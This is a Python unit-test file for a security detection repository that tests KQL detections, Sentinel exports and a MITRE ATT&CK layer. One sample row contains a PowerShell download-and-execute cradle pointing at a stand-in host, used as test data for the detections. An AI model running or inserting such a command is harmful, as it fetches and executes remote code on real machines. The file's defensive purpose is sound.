"""Testes unitários das ferramentas do repositório (compatível com pytest e unittest)."""
from __future__ import annotations

import json
import shutil
import tempfile
import unittest
from datetime import datetime, timezone
from pathlib import Path

from tools.common import DETECTIONS_DIR, load_all, load_table_schemas
from tools.export_sentinel import build_arm_template, build_attack_navigator_layer, export_all
from tools.generate_catalog import render_table, update_readme
from tools.kql_harness import build_test_query, evaluate, expand_rows, kql_literal, resolve_time
from tools.run_kql_tests import KustoError, parse_v2_response
from tools.validate import strip_kql_comments_and_strings, validate


class TestHarness(unittest.TestCase):
    def test_expand_rows_repeats_and_substitutes_nested_values(self) -> None:
        rows = [
            {
                "_repeat": 3,
                "UserPrincipalName": "user{i}@contoso-lab.com",
                "LocationDetails": {"city": "City-{i}"},
                "Tags": ["tag-{i}"],
            }
        ]
        expanded = expand_rows(rows)
        self.assertEqual(len(expanded), 3)
        self.assertEqual(expanded[0]["UserPrincipalName"], "user1@contoso-lab.com")
        self.assertEqual(expanded[2]["LocationDetails"]["city"], "City-3")
        self.assertEqual(expanded[1]["Tags"], ["tag-2"])

    def test_resolve_time_and_literals(self) -> None:
        now = datetime(2026, 12, 11, 12, 0, 0, tzinfo=timezone.utc)
        self.assertEqual(resolve_time("-15m", now), datetime(2026, 12, 11, 11, 45, 0, tzinfo=timezone.utc))
        self.assertEqual(resolve_time("-2d", now), datetime(2026, 12, 9, 12, 0, 0, tzinfo=timezone.utc))
        self.assertEqual(kql_literal(None, "string", now), '""')
        self.assertEqual(kql_literal(None, "long", now), "long(null)")
        self.assertEqual(kql_literal(True, "bool", now), "true")
        self.assertTrue(kql_literal({"a": 1}, "dynamic", now).startswith("dynamic("))

    def test_all_repo_cases_compile_cleanly_to_kql(self) -> None:
        schemas = load_table_schemas()
        detections = load_all(DETECTIONS_DIR)
        self.assertGreaterEqual(len(detections), 5)
        now = datetime(2026, 12, 11, 12, 0, 0, tzinfo=timezone.utc)
        total_cases = 0
        for det in detections:
            for case in det.tests["cases"]:
                total_cases += 1
                q = build_test_query(det, case, schemas, now=now)
                for table in det.tables:
                    self.assertIn(f"let {table} = datatable(", q)
                self.assertIn(det.query, q)
        self.assertGreaterEqual(total_cases, 20)

    def test_evaluate_assertions(self) -> None:
        rows = [
            {
                "IPAddress": "198.51.100.23",
                "RiskScore": 10,
                "CompromiseSuspected": True,
                "DecodedCommand": "IEX (New-Object Net.WebClient).DownloadString('http://x.test')",
                "Domains": '["a.mega.nz", "b.mega.nz"]',
            }
        ]
        self.assertEqual(
            evaluate(
                rows,
                {
                    "row_count": 1,
                    "rows_contain": [
                        {
                            "IPAddress": "198.51.100.23",
                            "RiskScore": 10,
                            "CompromiseSuspected": True,
                            "DecodedCommand": {"contains": "downloadstring"},
                            "Domains": ["a.mega.nz"],
                        }
                    ],
                },
            ),
            [],
        )
        failures = evaluate(rows, {"row_count": 2})
        self.assertEqual(len(failures), 1)


class TestKustoResponseParser(unittest.TestCase):
    def test_parses_primary_result(self) -> None:
        frames = [
            {"FrameType": "DataSetHeader"},
            {
                "FrameType": "DataTable",
                "TableKind": "PrimaryResult",
                "Columns": [{"ColumnName": "IP"}, {"ColumnName": "Count"}],
                "Rows": [["198.51.100.23", 12]],
            },
            {"FrameType": "DataSetCompletion", "HasErrors": False},
        ]
        self.assertEqual(parse_v2_response(frames), [{"IP": "198.51.100.23", "Count": 12}])

    def test_raises_on_kusto_error(self) -> None:
        frames = [{"FrameType": "DataSetCompletion", "HasErrors": True, "OneApiErrors": [{"message": "syntax"}]}]
        with self.assertRaises(KustoError):
            parse_v2_response(frames)


class TestValidationAndExports(unittest.TestCase):
    def test_strip_kql_ignores_comments_and_strings(self) -> None:
        q = '// comentario (desbalanceado\nSigninLogs | where UserAgent == "abc(def" | where TimeGenerated > ago(1h)'
        stripped = strip_kql_comments_and_strings(q)
        self.assertEqual(stripped.count("("), stripped.count(")"))
        self.assertNotIn("comentario", stripped)

    def test_repo_passes_validation_with_zero_errors_and_warnings(self) -> None:
        try:
            import jsonschema  # noqa: F401
        except ImportError:
            self.skipTest("jsonschema não instalado neste ambiente")
        rep = validate(DETECTIONS_DIR)
        self.assertEqual(rep.errors, [], f"Erros de validação: {rep.errors}")
        self.assertEqual(rep.warnings, [], f"Avisos de validação: {rep.warnings}")

    def test_validator_rejects_non_lab_ip_and_missing_playbook_phase(self) -> None:
        try:
            import jsonschema  # noqa: F401
        except ImportError:
            self.skipTest("jsonschema não instalado neste ambiente")
        with tempfile.TemporaryDirectory() as tmp:
            dst = Path(tmp) / "T1110.003-password-spraying"
            shutil.copytree(DETECTIONS_DIR / "T1110.003-password-spraying", dst)
            # Injeta IP público real nos testes
            tests_file = dst / "tests.yml"
            tests_file.write_text(
                tests_file.read_text(encoding="utf-8").replace("198.51.100.23", "8.8.8.8"),
                encoding="utf-8",
            )
            # Remove a fase de erradicação do playbook
            pb = dst / "playbook.md"
            pb.write_text(pb.read_text(encoding="utf-8").replace("## 3. Erradicação", "## 3. Outro"), encoding="utf-8")

            rep = validate(Path(tmp))
            joined = "\n".join(rep.errors)
            self.assertIn("8.8.8.8", joined)
            self.assertIn("erradicacao", joined)

    def test_sentinel_arm_and_mitre_layer_export(self) -> None:
        detections = load_all(DETECTIONS_DIR)
        arm = build_arm_template(detections)
        self.assertEqual(len(arm["resources"]), len(detections))
        for res in arm["resources"]:
            self.assertEqual(res["kind"], "Scheduled")
            self.assertTrue(res["properties"]["query"])
            self.assertTrue(res["properties"]["entityMappings"])

        layer = build_attack_navigator_layer(detections)
        self.assertEqual(layer["domain"], "enterprise-attack")
        tech_ids = {t["techniqueID"] for t in layer["techniques"]}
        self.assertTrue({"T1110.003", "T1059.001", "T1098.003", "T1567.002", "T1621"}.issubset(tech_ids))

        with tempfile.TemporaryDirectory() as tmp:
            arm_path, nav_path = export_all(DETECTIONS_DIR, Path(tmp))
            self.assertTrue(arm_path.exists())
            self.assertTrue(nav_path.exists())
            json.loads(arm_path.read_text(encoding="utf-8"))
            json.loads(nav_path.read_text(encoding="utf-8"))

    def test_catalog_renderer_and_updater(self) -> None:
        detections = load_all(DETECTIONS_DIR)
        table = render_table(detections)
        self.assertIn("T1110.003", table)
        self.assertIn("T1567.002", table)
        with tempfile.TemporaryDirectory() as tmp:
            rm = Path(tmp) / "README.md"
            rm.write_text("Header\n<!-- CATALOG:START -->\nold\n<!-- CATALOG:END -->\nFooter\n", encoding="utf-8")
            self.assertFalse(update_readme(rm, detections, check_only=True))
            self.assertTrue(update_readme(rm, detections, check_only=False))
            self.assertTrue(update_readme(rm, detections, check_only=True))


if __name__ == "__main__":
    unittest.main()
